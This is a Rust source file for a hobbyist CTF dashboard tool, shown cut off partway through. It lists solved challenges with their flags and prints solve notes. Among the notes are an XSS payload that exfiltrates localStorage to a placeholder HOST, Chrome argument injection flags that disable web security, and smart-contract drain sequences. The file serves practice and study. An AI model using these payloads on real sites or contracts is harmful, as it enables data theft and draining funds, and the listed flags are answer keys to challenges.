//! ctf — one tool and one panvim panel for the whole CTF repo.
//!
//! `ctf render` draws the operations board the panvim CTF panel shows; the
//! subcommands run native solvers (Nimbus, perceptron, RSA recon) or point at
//! the orchestrated ones (Coppersmith python, reentrancy node). "Just CTF for
//! all" — no new panvim panel per challenge.

mod nimbus;
mod perceptron;
mod rsa_recon;

use std::env;

const BOX_H: &str = "─";

#[derive(Clone)]
struct Challenge {
    id: &'static str,
    name: &'static str,
    cat: &'static str,
    technique: &'static str,
    origin: &'static str,
    status: Status,
    flag: Option<&'static str>,
    dir: &'static str,       // relative to CTF root
    writeup: &'static str,   // relative to CTF root, "" if none
    solver: &'static str,    // human description of how it runs
    native: bool,            // true = this tool solves it in Rust
}

#[derive(Clone, Copy, PartialEq)]
enum Status {
    Solved,
    Ready,      // exploit built, needs live target
    InProgress, // partial — some answers/stages solved, not yet complete
}

impl Status {
    fn glyph(self) -> &'static str {
        match self {
            Status::Solved => "SOLVED",
            Status::Ready => "READY ",
            Status::InProgress => "WIP   ",
        }
    }
    fn tag(self) -> &'static str {
        match self {
            Status::Solved => "ok",
            Status::Ready => "warn",
            Status::InProgress => "warn",
        }
    }
}

fn registry() -> Vec<Challenge> {
    vec![
        Challenge {
            id: "g1",
            name: "Corrupted RSA Key",
            cat: "crypto",
            technique: "Coppersmith known-high-bits",
            origin: "picoCTF · Dachshund",
            status: Status::Solved,
            flag: Some("picoCTF{d741543f172970457e6a9aaa890935b8}"),
            dir: "The Gauntlet/1",
            writeup: "The Gauntlet/1/WRITEUP.md",
            solver: "python-flint LLL + top-bits brute force (orchestrated)",
            native: false,
        },
        Challenge {
            id: "g2",
            name: "Corrupted RSA (scattered gaps)",
            cat: "crypto",
            technique: "Herrmann-May multivariate",
            origin: "picoCTF · Dachshund",
            status: Status::Solved,
            flag: Some("picoCTF{1d68da1447328c3f11541d076c9c613957d86566}"),
            dir: "The Gauntlet/2",
            writeup: "The Gauntlet/2/WRITEUP.md",
            solver: "fpylll Herrmann-May lattice + nullspace (orchestrated)",
            native: false,
        },
        Challenge {
            id: "g3",
            name: "Clouds / Nimbus",
            cat: "crypto",
            technique: "Furman differential",
            origin: "picoCTF 2021 · Clouds",
            status: Status::Solved,
            flag: Some("19d12c1185055ae2"),
            dir: "The Gauntlet/3",
            writeup: "The Gauntlet/3/WRITEUP.md",
            solver: "native Rust: ctf nimbus",
            native: true,
        },
        Challenge {
            id: "bank",
            name: "VulnBank vault",
            cat: "chain",
            technique: "reentrancy drain",
            origin: "CyLab · Reentrance",
            status: Status::Ready,
            flag: None,
            dir: "blockchain",
            writeup: "blockchain/bug.txt",
            solver: "node.js: deploy Attacker.sol, drain to 0 (live node)",
            native: false,
        },
        Challenge {
            id: "nx",
            name: "Neuron Express 2D-0",
            cat: "ml/pwn",
            technique: "integer half-plane separator",
            origin: "CyLab Academy",
            status: Status::Solved,
            flag: None,
            dir: "neuron_express_2d0",
            writeup: "",
            solver: "native maths (ctf perceptron) + python oracle driver",
            native: true,
        },
        Challenge {
            id: "web",
            name: "cancri-sp",
            cat: "web",
            technique: "arg injection -> self-CDP",
            origin: "picoCTF 2023 · cancri-sp",
            status: Status::Solved,
            flag: Some("academy{a6ae08ad}"),
            dir: "The Gauntlet/web exploitation",
            writeup: "The Gauntlet/web exploitation/WRITEUP.md",
            solver: "launcher arg-injection + self-CDP (exploit.html) via a CSP-free host",
            native: false,
        },
        Challenge {
            id: "art",
            name: "liveart",
            cat: "web",
            technique: "React is= XSS -> bot storage",
            origin: "picoCTF Live Art · CyLab",
            status: Status::Solved,
            flag: Some("academy{beam_me_up_reacty_9a1c5ed9}"),
            dir: "The Gauntlet/liveart",
            writeup: "The Gauntlet/liveart/WRITEUP.md",
            solver: "is= custom-element onerror XSS; direct /fan-mail submit, beacon localStorage",
            native: false,
        },
        Challenge {
            id: "enc",
            name: "investigation_encoded_1",
            cat: "rev",
            technique: "prefix-code from rodata",
            origin: "CyLab Academy",
            status: Status::Solved,
            flag: Some("encodedkngiflfpdd"),
            dir: "The Gauntlet/Forensics/investigation_encoded_1",
            writeup: "The Gauntlet/Forensics/investigation_encoded_1/WRITEUP.md",
            solver: "objdump .rodata tables + python greedy prefix decode (solve.py)",
            native: false,
        },
        Challenge {
            id: "ant",
            name: "ANT Farm",
            cat: "crypto",
            technique: "Dual_EC backdoor + biased-nonce ECDSA",
            origin: "niteCTF 2026 · ANT Farm",
            status: Status::Solved,
            flag: Some("nite{y0ur_rn6_b3l0n65_70_7h3m}"),
            dir: "nitectf/ANT Farm",
            writeup: "nitectf/ANT Farm/WRITEUP.md",
            solver: "BSGS small-e Dual_EC backdoor; pairing-DH decrypt f1 + 1-sig ECDSA d_top brute f2 (solve.py)",
            native: false,
        },
        Challenge {
            id: "gas",
            name: "Gas Mirage",
            cat: "evm-rev",
            technique: "log content separable from gas maze -> brute K",
            origin: "niteCTF 2026 · Gas Mirage",
            status: Status::Solved,
            flag: Some("nite{b0ul3vard_0f_br0k3n_0pc0de5}"),
            dir: "nitectf/Gas Mirage",
            writeup: "nitectf/Gas Mirage/WRITEUP.md",
            solver: "disasm 283B Osaka machine; LOG0 = keccak256(K)^CONST, K=calldata[2:4]; brute 16-bit K (brute.py)",
            native: false,
        },
        Challenge {
            id: "hook",
            name: "Hook's Exchange Services",
            cat: "chain",
            technique: "hook rebate wrong-token -> flash drain",
            origin: "niteCTF 2026 · Hook's Exchange Services",
            status: Status::Solved,
            flag: Some("nite{y0u_s70le_fr0m_c4p741n_h00k_r3sp3ct}"),
            dir: "nitectf/Hook'sExchangeServices",
            writeup: "nitectf/Hook'sExchangeServices/WRITEUP.md",
            solver: "RewardHook rebate sized in input token, paid in output token; zero-capital flash drain (Exploit.sol)",
            native: false,
        },
        Challenge {
            id: "coin",
            name: "nitecoin",
            cat: "chain",
            technique: "reentrancy + permissionless bridge retry",
            origin: "niteCTF 2026 · nitecoin",
            status: Status::Solved,
            flag: Some("nite{br0_y0u_r0bbed_n0w_m3_1m_s4d}"),
            dir: "nitectf/nitecoin",
            writeup: "nitectf/nitecoin/WRITEUP.md",
            solver: "releaseCollateral sends ETH pre-decrement; retryDelivery() replays pending -> double 5-ETH release (Exploit.sol)",
            native: false,
        },
        Challenge {
            id: "mono",
            name: "Monolith",
            cat: "rev",
            technique: "unhashed feature seed -> truncated mod-p LCG -> lattice (BKZ)",
            origin: "niteCTF 2026 · Monolith",
            status: Status::Solved,
            flag: Some("nite{2ba87cda024ebde7d61c00e402f00280}"),
            dir: "nitectf/Monolith",
            writeup: "nitectf/Monolith/WRITEUP.md",
            solver: "44 cairns leak low 4 bits of raw LCG states; fplll BKZ-30 recovers x0 = seed (solve/solve.py, run on ipanlinux)",
            native: false,
        },
        Challenge {
            id: "rom",
            name: "BrokenRom",
            cat: "rev",
            technique: "digest-forced ROM repair -> time()-seeded XOR-chain cipher",
            origin: "niteCTF 2026 · BrokenRom",
            status: Status::Solved,
            flag: Some("nite{Bru71n_4w4y}"),
            dir: "nitectf/BrokenRom",
            writeup: "nitectf/BrokenRom/WRITEUP.md",
            solver: "fix sectionB via baked-in sha256 brute; bit-exact VM interp; encoder cipher out[i]=out[i-1]^S_R[in[i]] with time()-seeded sbox; brute seed T=1795326274 -> invert vs masks + sha256 (solve/03_recover_flag.py)",
            native: false,
        },
        Challenge {
            id: "espa",
            name: "mos espa",
            cat: "misc",
            technique: "reverse the WASM race sim -> clone the bots' own steering law -> distill into the mandated MLP policy",
            origin: "niteCTF 2026 · mos espa",
            status: Status::Solved,
            flag: Some("nite{0r3g0n_duck5_l3v3l_c0m3b4ck_frfr_d9823a030ef}"),
            dir: "nitectf/mos espa",
            writeup: "nitectf/mos espa/WRITEUP.md",
            solver: "headless WASM harness; reverse gate-pass rule + dynamics + bots' velocity-target steering law (func29/func32); CEM-tune a fumble-free teacher (17 s/gate, wins); behavior-clone + DAgger into the 128-128-128-4 tanh MLP; serialize DRONEPOL .bin stamped with the live round_id (policy round-agnostic, make_bin.mjs re-stamps); user uploads with CTFd token",
            native: false,
        },
        Challenge {
            id: "gob2",
            name: "The Gardens of Babylon II",
            cat: "rev",
            technique: "per-instance re-encoded alien ISA -> anchor + beam-search codebook recovery -> SSA invert of a Feistel/ARX check",
            origin: "niteCTF 2026 · The Gardens of Babylon II",
            status: Status::Solved,
            flag: Some("nite{1_r34d_4_t0ngu3_th4t_d13d_w1th_m3}"),
            dir: "nitectf/gardens-of-babylon II",
            writeup: "nitectf/gardens-of-babylon II/WRITEUP.md",
            solver: "solve/n26.py: banner->PRINT, read phase->LDI/IN/OP2/STORE, branch->BR, constrained beam for the 8 ALU ops + LOAD, structural roles, fixpoint inversion; 300/300 CHECK OK, RUN 6/6 ~0.1 s each (run on ipanlinux)",
            native: false,
        },
        Challenge {
            id: "vice",
            name: "Vice City",
            cat: "foren",
            technique: "Windows memory forensics (vol3): DLL-sideload + LOLBin chain, DKOM-hidden proc, token theft, BYOVD device/SD analysis",
            origin: "niteCTF 2026 · Vice City",
            status: Status::Solved,
            flag: Some("nite{4ll_y0u_h4d_7o_w45_g37_0n_7h3_d4mn_7r41n_CJ}"),
            dir: "nitectf/Vice ciy",
            writeup: "nitectf/Vice ciy/NOTES.md",
            solver: "5GB Win11 dump; 11-question TLS quiz (solver/quiz.py replays answers, server retries wrong Q). ALL 11 CONFIRMED: Q1-7 (Zone.Identifier referrer, snmpapi.dll TimeDateStamp, BGInfo OriginalFilename, rundll32/amdfwtk LOLBin, FILE_DEVICE_SECURE_OPEN, hidden cmd 7592 EPROCESS, lsass token); Q8 device_SD = 0x9387c9217e10_0xdf0ba64fe660 (SD is in _DEVICE_OBJECT.SecurityDescriptor at body+0x110, NOT the object header which is 0 — that was the long block); Q9 0x222030 (MmMapIoSpace write IOCTL); Q10 0x31657308 (phys addr of hidden _EPROCESS.Token @+0x248); Q11 index 5 (cleared SysmonDrv slot in PspCreateProcessNotifyRoutine). All on ipanlinux (~/vicecity, vol3 venv). See NOTES.md",
            native: false,
        },
    ]
}

fn ctf_root() -> String {
    env::var("CTF_ROOT").unwrap_or_else(|_| {
        let home = env::var("HOME").unwrap_or_default();
        format!("{home}/Projects/Hobby/CTF")
    })
}

fn term_cols() -> usize {
    env::var("PANVIM_COLS")
        .ok()
        .and_then(|s| s.trim().parse::<usize>().ok())
        .filter(|&c| c >= 40)
        .unwrap_or(100)
}

/// The operations board — plain text, coloured by the panel's syntax.tsv.
fn render() {
    let chs = registry();
    let cols = term_cols().min(120);
    let solved = chs.iter().filter(|c| c.status == Status::Solved).count();
    let ready = chs.iter().filter(|c| c.status == Status::Ready).count();
    let wip = chs.iter().filter(|c| c.status == Status::InProgress).count();

    println!();
    println!(
        "  THE GAUNTLET · ctf operations board     {} solved · {} armed · {} wip · {} total",
        solved,
        ready,
        wip,
        chs.len()
    );
    println!("  {}", BOX_H.repeat(cols.saturating_sub(4)));
    println!(
        "  {:<4} {:<30} {:<7} {:<30} {}",
        "ID", "CHALLENGE", "CAT", "TECHNIQUE", "STATUS"
    );
    println!("  {}", BOX_H.repeat(cols.saturating_sub(4)));
    for c in &chs {
        let mark = if c.native { "●" } else { "○" };
        println!(
            "  {:<4} {} {:<28} {:<7} {:<30} [{}]",
            c.id,
            mark,
            trunc(c.name, 28),
            c.cat,
            trunc(c.technique, 30),
            c.status.glyph()
        );
    }
    println!();
    println!("  FLAGS");
    for c in &chs {
        match c.flag {
            Some(f) => println!("    {:<4} {}", c.id, f),
            None if c.status == Status::Ready => {
                println!("    {:<4} (revealed on drain — run the exploit)", c.id)
            }
            None if c.status == Status::InProgress => {
                println!("    {:<4} (partial — finish the quiz, see the challenge NOTES.md)", c.id)
            }
            None => println!("    {:<4} (server-printed — run the solver)", c.id),
        }
    }
    println!();
    println!("  ● native Rust solver   ○ orchestrated (python/node)");
    println!("  Space keys · s show · w writeup · k rsa-recon · r how-to · n nimbus · t selftest");
    println!();
}

fn trunc(s: &str, n: usize) -> String {
    if s.chars().count() <= n {
        s.to_string()
    } else {
        let mut t: String = s.chars().take(n.saturating_sub(1)).collect();
        t.push('…');
        t
    }
}

fn find<'a>(chs: &'a [Challenge], id: &str) -> Option<&'a Challenge> {
    chs.iter().find(|c| c.id == id)
}

fn show(id: &str) {
    let chs = registry();
    let Some(c) = find(&chs, id) else {
        eprintln!("ctf: unknown challenge '{id}' (try: ctf list)");
        std::process::exit(2);
    };
    let root = ctf_root();
    println!();
    println!("  {} — {}", c.id, c.name);
    println!("  {}", BOX_H.repeat(60));
    println!("  category   {}", c.cat);
    println!("  technique  {}", c.technique);
    println!("  origin     {}", c.origin);
    println!("  status     {}", c.status.glyph().trim());
    println!("  flag       {}", c.flag.unwrap_or("(not a static string)"));
    println!("  dir        {}/{}", root, c.dir);
    if !c.writeup.is_empty() {
        println!("  writeup    {}/{}", root, c.writeup);
    }
    println!("  solver     {}", c.solver);
    println!();
}

fn writeup(id: &str) {
    let chs = registry();
    let Some(c) = find(&chs, id) else {
        eprintln!("ctf: unknown challenge '{id}'");
        std::process::exit(2);
    };
    if c.writeup.is_empty() {
        println!("  {} — no writeup file (see dir {}/{})", c.id, ctf_root(), c.dir);
        return;
    }
    let path = format!("{}/{}", ctf_root(), c.writeup);
    match std::fs::read_to_string(&path) {
        Ok(s) => print!("{s}"),
        Err(e) => {
            eprintln!("ctf writeup: {path}: {e}");
            std::process::exit(1);
        }
    }
}

fn recon(id: &str) {
    let chs = registry();
    let Some(c) = find(&chs, id) else {
        eprintln!("ctf: unknown challenge '{id}'");
        std::process::exit(2);
    };
    if c.cat != "crypto" || !c.technique.contains("Coppersmith") && !c.technique.contains("Herrmann")
    {
        println!("  {} — key recon is for the corrupted-RSA challenges (g1, g2).", c.id);
        return;
    }
    let path = format!("{}/{}/private.key", ctf_root(), c.dir);
    rsa_cmd(&[path]);
}

fn solve(id: &str) {
    let chs = registry();
    let Some(c) = find(&chs, id) else {
        eprintln!("ctf: unknown challenge '{id}'");
        std::process::exit(2);
    };
    let root = ctf_root();
    println!();
    println!("  how to solve {} — {}", c.id, c.name);
    println!("  {}", BOX_H.repeat(60));
    match c.id {
        "g1" => {
            println!("  native recon : ctf recon g1");
            println!("  solver       : embedded in WRITEUP.md §5 (Coppersmith known-high-bits)");
            println!("  deps         : pip install pycryptodome sympy python-flint");
            println!("  run from     : {root}/{}", c.dir);
            println!("  faster       : SageMath f.small_roots (WRITEUP §5)");
        }
        "g2" => {
            println!("  native recon : ctf recon g2");
            println!("  solver       : embedded in WRITEUP.md §5 (Herrmann-May multivariate)");
            println!("  deps         : pycryptodome sympy python-flint fpylll (brew install fplll)");
            println!("  run from     : {root}/{}", c.dir);
        }
        "g3" => {
            println!("  native (offline, no server):");
            println!("    ctf nimbus verify      round-trip + crack + flag");
            println!("    ctf nimbus flag        {}", c.flag.unwrap_or(""));
            println!("    ctf nimbus keys        the 5 recovered round keys");
            println!("  live gather + crack:");
            println!("    python3 '{root}/{}/standalone_solve.py'", c.dir);
        }
        "bank" => {
            println!("  exploit      : {root}/{}/attacker.sol (reentrancy)", c.dir);
            println!("  driver       : node '{root}/{}/node.js'", c.dir);
            println!("  deps         : npm i solc ethers   (needs the live eth node)");
            println!("  effect       : deploy, attack{{value:1 ETH}}, drain bank -> 0, flag revealed");
        }
        "nx" => {
            println!("  native maths : ctf perceptron       (offline selftest)");
            println!("  offline check: python3 '{root}/{}/solve.py' --selftest", c.dir);
            println!("  live solve   : python3 '{root}/{}/solve.py' HOST PORT", c.dir);
            println!("  calibrate    : add --calibrate to dump the raw oracle reply first");
        }
        "web" => {
            println!("  bug          : run.sh interpolates the submitted URL unquoted ($1)");
            println!("  inject       : --remote-debugging-port=9222 --remote-allow-origins=*");
            println!("                 --disable-web-security --allow-running-insecure-content");
            println!("  page         : {root}/{}/exploit.html (self-CDP: read file:///challenge/)", c.dir);
            println!("  host it      : a CSP-FREE host (webhook.site sends script-src 'none')");
            println!("                 e.g. python3 -m http.server behind localhost.run");
            println!("  fire         : /bot?target=http://HOST/ <injected flags>  (needs a live instance)");
        }
        "art" => {
            println!("  sink         : viewer spreads URL-hash params onto <img> ({{...params}})");
            println!("  bypass       : is=1 -> React 17 treats <img> as custom element -> emits onerror");
            println!("  trigger      : src=zzz 404s to HTML -> img decode fails -> native onerror fires");
            println!("  inject (url) : http://localhost:4000/drawing/x#is=1&src=zzz&onerror=<exfil>");
            println!("  exfil        : new Image().src='HOST/flag?f='+encodeURIComponent(JSON.stringify(localStorage))");
            println!("  deliver      : POST it directly to /fan-mail (accepts localhost; full bot window)");
            println!("  host         : cloudflared --protocol http2 (QUIC blocked); flag in localStorage.username");
            println!("  repro        : bash '{root}/{}/solve.sh' CHAL_HOST:PORT YOUR_HOST_URL", c.dir);
        }
        "enc" => {
            println!("  recon        : nm <bin> | grep ' [TtRr] '   (secret@0x2020, matrix@0x2060)");
            println!("  tables       : objdump -s -j .rodata <bin>   (secret=37B pool, matrix=27 pairs)");
            println!("  structure    : matrix (len,off); off=cumsum(len); codeword=secret[off:off+len] MSB-first");
            println!("  alphabet     : isValid -> a-z + space = 27 ; idx = char-'a', space->26");
            println!("  decode       : python3 -I '{root}/{}/solve.py'  (greedy prefix, prefix-free)", c.dir);
            println!("  verify       : re-encode the plaintext -> reproduces output byte-for-byte");
        }
        "ant" => {
            println!("  rng          : Dual_EC_DRBG — step s_{{k+1}}=x(s_k·P), out o_k=x(s_k·Q); P=G256");
            println!("  backdoor     : per-tap Q, but SMALL e with G=e·Q — BSGS G over base Q (tapB e=721233)");
            println!("  predict      : output pt R_k (brute 16 low bits) -> s_{{k+1}}=x(e·R_k) -> march outputs");
            println!("  f1 (pairing) : predict o4,o5 -> _a,keph; shared = tate(B, warp(G))^keph  (no dB needed)");
            println!("                 reduced-tate exp (p^2-1)/ORD in GF(p^2); key=sha256(pack(shared))[:16]; AES-CTR");
            println!("  f2 (ecdsa)   : only 1 sig; nonce k=(d_top<<236)+ck, d_top=d2>>100, ck from the chain");
            println!("                 brute d_top in [0,2^20), solve d_low, keep unique d_low<2^100 -> d2 (=f2)");
            println!("  capture      : python3 '{root}/{}/session.py'   (taps, 3 leaks, G/B/ct, spends 1 sig)", c.dir);
            println!("  solve        : python3 '{root}/{}/solve.py'      (session.json -> both halves + flag)", c.dir);
        }
        "gas" => {
            println!("  machine      : 283B Osaka EVM; entry CALLER==ADDRESS -> inner(0xcb), else outer");
            println!("  mirage       : jump target = (A ^ gasDelta ^ 0x1ce0)&0xffff; delta=MSTORE mem-expand cost");
            println!("  log          : LOG0 content = keccak256(K)^CONST ++ (keccak256(h1)[0]^0xcd); K=calldata[2:4]");
            println!("  key insight  : gas maze only GATES the log; content depends on 16-bit K alone");
            println!("  disasm       : python3 -I '{root}/{}/solve/disasm.py' '{root}/{}/handout/bytecode.txt'", c.dir, c.dir);
            println!("  solve        : cd '{root}/{}/solve' && PYTHONPATH=. python3 brute.py  -> K=0x0fe4", c.dir);
        }
        "hook" => {
            println!("  target       : isSolved() == weth.balanceOf(vault) < 1 ether; pool 100 WETH / 100000 NITE");
            println!("  bug          : RewardHook rebate = amtIn*fee/1e6/2 (INPUT token) but Vault credits it in OUTPUT token");
            println!("  leverage     : NITE->WETH swap mints a WETH rebate ~1000x value; reserves unchanged (phantom)");
            println!("  flash        : unlock() needs all deltas=0; zero capital, only takes (no settle/approvals)");
            println!("  seq          : swap NITE->WETH X=66430; swap WETH->NITE Y~40.083; take NITE resid; take WETH -> vault 0.595");
            println!("  verify       : cd '{root}/{}/exploit' && forge install foundry-rs/forge-std && forge test -vv", c.dir);
            println!("  sim          : python3 -I '{root}/{}/exploit/sim/solve_search.py'", c.dir);
            println!("  live         : SETUP=<addr> forge script script/Run.s.sol --rpc-url $RPC_URL --private-key $PRIVKEY --broadcast");
        }
        "coin" => {
            println!("  target       : isSolved() == vault.balance == 0; vault holds 10 ETH, locked[BORROWER]=5");
            println!("  bug1         : Vault.releaseCollateral sends ETH to liquidator BEFORE `locked -= amount` (CEI violation)");
            println!("  bug2         : Bridge.retryDelivery() is permissionless; replays `pending` until a delivery clears it");
            println!("  seq          : flashLoan 10000 NITE -> liquidate(BORROWER) -> 5-ETH release");
            println!("                 in receive(): bridge.retryDelivery() -> 2nd 5-ETH release (locked still reads 5) -> vault 0");
            println!("  capital      : NITE debt flash-loaned and repaid inside liquidate (zero capital)");
            println!("  verify       : cd '{root}/{}/exploit' && forge install foundry-rs/forge-std && forge test -vvv", c.dir);
            println!("  live         : SETUP=<addr> forge script script/Run.s.sol --rpc-url $RPC_URL --private-key $PRIVKEY --broadcast");
        }
        "mono" => {
            println!("  target       : recover the 128-bit worldgen seed behind chal.wrld; flag = nite{{<seed hex>}}");
            println!("  bug          : feature entry 3 has mode 4 (&3 = 0) -> no SipHash; LCG x0 = (hi:lo^salt) mod 2^128-159");
            println!("  leak         : each cairn = low 4 bits of a raw LCG state (cap height + carved arm); 44 cairns = 176 bits");
            println!("  solve        : y_j = C_j*y_0 + D_j mod p, centred + Kannan embedding, fplll BKZ-30 (dim 45, <1 s)");
            println!("  run          : ssh ipanlinux 'cd ~/monolith && python3 -I solve.py handout/chal.wrld'");
            println!("  verify       : worldgen 2ba87cda024ebde7d61c00e402f00280 regen.wrld -> decompressed == chal (909592 B)");
        }
        "rom" => {
            println!("  layer1 fix   : broken=orig^mask; i<17 mask=f(encflag[i]), i>=17 mask=f(pcg64); sectionA leaks low nibbles");
            println!("                 baked-in sha256(sectionB)=6473017a.. forces ~2.9e12 high-nibble brute -> fixed.nte");
            println!("  layer2 vm    : self-permuting register VM; bit-exact interp (time() low-32 seed; CMP greater-flag 0x8)");
            println!("  layer3       : fixed ROM is an ENCODER (flag.txt->encflag); TracerPid anti-debug (LD_PRELOAD status redirect)");
            println!("  cipher       : out[i]=out[i-1]^S_R[in[i]], IV=0; rand() once -> R; S_R = time()-seeded 64-sbox over [A-Za-z0-9_{{]");
            println!("  break        : brute time() via f(enc(\"nite{{\",T)[0:5])==masks -> T=1795326274 (~17d before mtime)");
            println!("  fix+build    : python3 -I solve/01_fix_rom_masks.py; 01b/01c (gcc brute); 01d_rebuild_fixed_rom.py");
            println!("  recover      : python3 -I '{root}/{}/solve/03_recover_flag.py' 1795326274 '{root}/{}/BrokenRom/flag.sha256'", c.dir, c.dir);
            println!("  verify       : python3 -I solve/cipher_closedform.py (self-test); printf %s nite{{Bru71n_4w4y}} | sha256sum == dac067921f..");
        }
        "espa" => {
            println!("  challenge    : upload a .bin MLP policy; judge runs it on 20 hidden seeds, need 16 WINS");
            println!("                 win = thread all 369 gates AND all 3 bots still <369 when you finish");
            println!("  harness      : round-N.wasm (public /rounds/round-N.wasm, sha-checked); headless Node harness");
            println!("                 exports x2=obs(32) x3=act(4) x4=gates(369) x5=create x7=reset x8=step x9=state xb=done xc=gates xd=won");
            println!("  gate-pass    : inside radius AND |wrap(heading - gate_heading)| <= 0.45 rad (func32)");
            println!("  dynamics     : w=clamp(0.85w+0.3*steer,+-2.5); v=clamp(0.985v(1-0.25|turn|)+thrust,+-12); dt~0.05 (func29)");
            println!("  key insight  : the BOTS' own steering (func32) is a velocity-target law pacing ~24 s/gate WITH 25% fumble");
            println!("                 -> a fumble-free copy is ~17 s/gate, fast enough to beat their 86-gate head start");
            println!("  teacher      : reimplement bot law, CEM-tune 13 gains -> wins 50/50 @ 17.1 s/gate (botcem.mjs)");
            println!("  distill      : behavior-clone (collect.mjs) + DAgger into 128-128-128-4 tanh MLP (train.mjs, pure-JS on ipanlinux)");
            println!("  obs-only     : MLP sees 4 stacked obs frames (128); eval obs-only -> 93-100% across rounds (evalmlp.mjs)");
            println!("  .bin fmt     : DRONEPOL header (magic8 + ver u32 + round_id u32 + FNV-1a-64(body) u64) + 33540 LE f32 weights");
            println!("  serialize    : node make_bin.mjs policy.bin  (fetches live /api/round, stamps round_id to match X-Round-Id)");
            println!("  upload       : policy round-agnostic; rounds roll fast (~min) -> re-stamp RIGHT BEFORE upload; user uploads w/ CTFd token");
            println!("  verify       : node verify.mjs policy.bin <round> <wasm>  -> parses .bin, checks FNV, re-evals obs-only from the bin");
        }
        "gob2" => {
            println!("  service      : ncat --ssl thegardensofbabylonii.challsa.nitectf.com 1337 ; PRACTICE/CHECK unlimited, RUN = 6 x 20 s");
            println!("  machine      : bitstream ISA, random 3-6 bit prefix-code opcodes per instance; r3 regs; i8/i6/i64/t16 operands");
            println!("  isa          : PRINT HALT LDI IN OP2(rA=rA>>8|rT<<56) STORE LOAD BR(jnz t16) MOV XOR OR ADD SUB MUL SHR ROL");
            println!("  anchors      : banner -> PRINT; WELCOME/DENIED gap -> HALT; DENIED bit offset as t16 -> BR; read phase -> LDI/IN/OP2/STORE");
            println!("  beam         : 6x[r,r] + 2x[r,i6] + LOAD; score def-before-use, LDI consumed, LOAD from stored slot; must land on BR");
            println!("  roles        : OR->acc; MOV/SHR/XOR from t=x;t>>=k;x^=t; other i6 = ROL; odd consts = MUL; ADD/SUB tried both");
            println!("  invert       : SSA over 4 LE key words, fixpoint fwd-eval + backward inverse; key must be printable n26{{...}}");
            println!("  run          : ssh ipanlinux 'cd ~/gob2 && python3 -I bench.py 1000 1300 && python3 -I run.py'");
        }
        "vice" => {
            println!("  STATUS       : SOLVED — all 11 confirmed -> nite{{4ll_y0u_h4d_7o_w45_g37_0n_7h3_d4mn_7r41n_CJ}}");
            println!("  service      : ncat --ssl vicecity.challsa.nitectf.com 1337 — 11-question quiz, all correct -> flag");
            println!("  handout      : 5GB Win11 build-26100 memory.raw (Proton Drive); all vol3 work on ssh ipanlinux ~/vicecity");
            println!("  harness      : solver/quiz.py replays an answers file line-by-line; server RE-ASKS same Q on wrong answer (stack guesses)");
            println!("  chain        : GTA6 pirate zip -> validator.exe(=BGInfo LOLBin) sideloads snmpapi.dll -> rundll32 amdfwtk.dll,AMDFirmwareInit");
            println!("                 -> hidden cmd 7592 (DKOM-unlinked, ping sleep) -> BYOVD BiosToolCommonDriver.sys -> steals lsass SYSTEM token");
            println!("  Q1 referrer  : https://scene404.to/releases/gta6-pc-b2026   (Zone.Identifier MotW stream)");
            println!("  Q2 timestamp : 0x6b19513d   (snmpapi.dll COFF TimeDateStamp; PE carved from raw after host exit)");
            println!("  Q3 origname  : BGInfo.exe   (validator.exe version-resource OriginalFilename)");
            println!("  Q4 lolbin    : rundll32.exe,amdfwtk.dll,AMDFirmwareInit");
            println!("  Q5 charflag  : FILE_DEVICE_SECURE_OPEN   (missing device characteristic)");
            println!("  Q6 eprocess  : 0x9387c9f330c0   (hidden cmd 7592; psscan not pslist)");
            println!("  Q7 token     : lsass.exe   (whose SYSTEM token 7592 now holds)");
            println!("  Q8 dev_SD    : 0x9387c9217e10_0xdf0ba64fe660   KEY: SD is in _DEVICE_OBJECT.SecurityDescriptor @ body+0x110,");
            println!("                 NOT the object header (which is 0 for IoCreateDevice devices). SD parses: SYSTEM+Admins full.");
            println!("  Q9 ioctl     : 0x222030   (worker 0x1400031a0 calls MmMapIoSpace then rep movs INTO mapped phys = write)");
            println!("  Q10 phys     : 0x31657308   (phys of hidden _EPROCESS.Token @+0x248; vol3 layer.mapping VA->PA)");
            println!("  Q11 slot     : 5   (PspCreateProcessNotifyRoutine hole = SysmonDrv's cleared process-create callback)");
            println!("  plugins      : solver/plugins/{{sdcheck,sdparse,tokpa,pspidx}}.py  (ISF offsets, SD parse, VA->PA, array dump)");
            println!("  writeup      : nitectf/Vice ciy/NOTES.md has every proof and the winning solver/ans_SOLVED.txt");
        }
        _ => {}
    }
    println!();
}

fn list(json: bool) {
    let chs = registry();
    if json {
        print!("[");
        for (i, c) in chs.iter().enumerate() {
            if i > 0 {
                print!(",");
            }
            print!(
                "{{\"id\":\"{}\",\"name\":\"{}\",\"cat\":\"{}\",\"technique\":\"{}\",\"status\":\"{}\",\"native\":{},\"flag\":{}}}",
                c.id,
                c.name,
                c.cat,
                c.technique,
                c.status.tag(),
                c.native,
                match c.flag {
                    Some(f) => format!("\"{}\"", f),
                    None => "null".into(),
                }
            );
        }
        println!("]");
    } else {
        for c in &chs {
            println!("{:<5} {:<32} {}", c.id, c.name, c.status.glyph().trim());
        }
    }
}

fn flag(id: Option<&str>) {
    let chs = registry();
    match id {
        Some(id) => match find(&chs, id).and_then(|c| c.flag) {
            Some(f) => println!("{f}"),
            None => {
                eprintln!("ctf: no static flag for '{id}' (run its solver)");
                std::process::exit(2);
            }
        },
        None => {
            for c in &chs {
                if let Some(f) = c.flag {
                    println!("{:<5} {}", c.id, f);
                }
            }
        }
    }
}

fn selftest() -> i32 {
    let mut fail = 0;
    let runs: Vec<(&str, Result<String, String>)> = vec![
        ("nimbus", nimbus::selftest()),
        ("perceptron", perceptron::selftest(3000)),
        ("rsa-recon", rsa_recon::selftest()),
    ];
    for (name, r) in runs {
        match r {
            Ok(msg) => println!("  [PASS] {msg}"),
            Err(e) => {
                println!("  [FAIL] {name}: {e}");
                fail += 1;
            }
        }
    }
    if fail == 0 {
        println!("  all native solvers verified.");
        0
    } else {
        println!("  {fail} selftest(s) failed.");
        1
    }
}

fn nimbus_cmd(args: &[String]) {
    match args.first().map(|s| s.as_str()) {
        Some("flag") | None => {
            let f = nimbus::decrypt_flag(&nimbus::KEYS);
            println!("flag: {f}");
        }
        Some("keys") => {
            for (i, k) in nimbus::KEYS.iter().enumerate() {
                println!("k{i} = {:#018x}", k);
            }
        }
        Some("verify") => match nimbus::selftest() {
            Ok(m) => println!("{m}"),
            Err(e) => {
                eprintln!("nimbus verify failed: {e}");
                std::process::exit(1);
            }
        },
        Some("enc") => {
            if let Some(hx) = args.get(1) {
                match u64::from_str_radix(hx.trim_start_matches("0x"), 16) {
                    Ok(x) => println!("{:016x}", nimbus::enc(x, &nimbus::KEYS)),
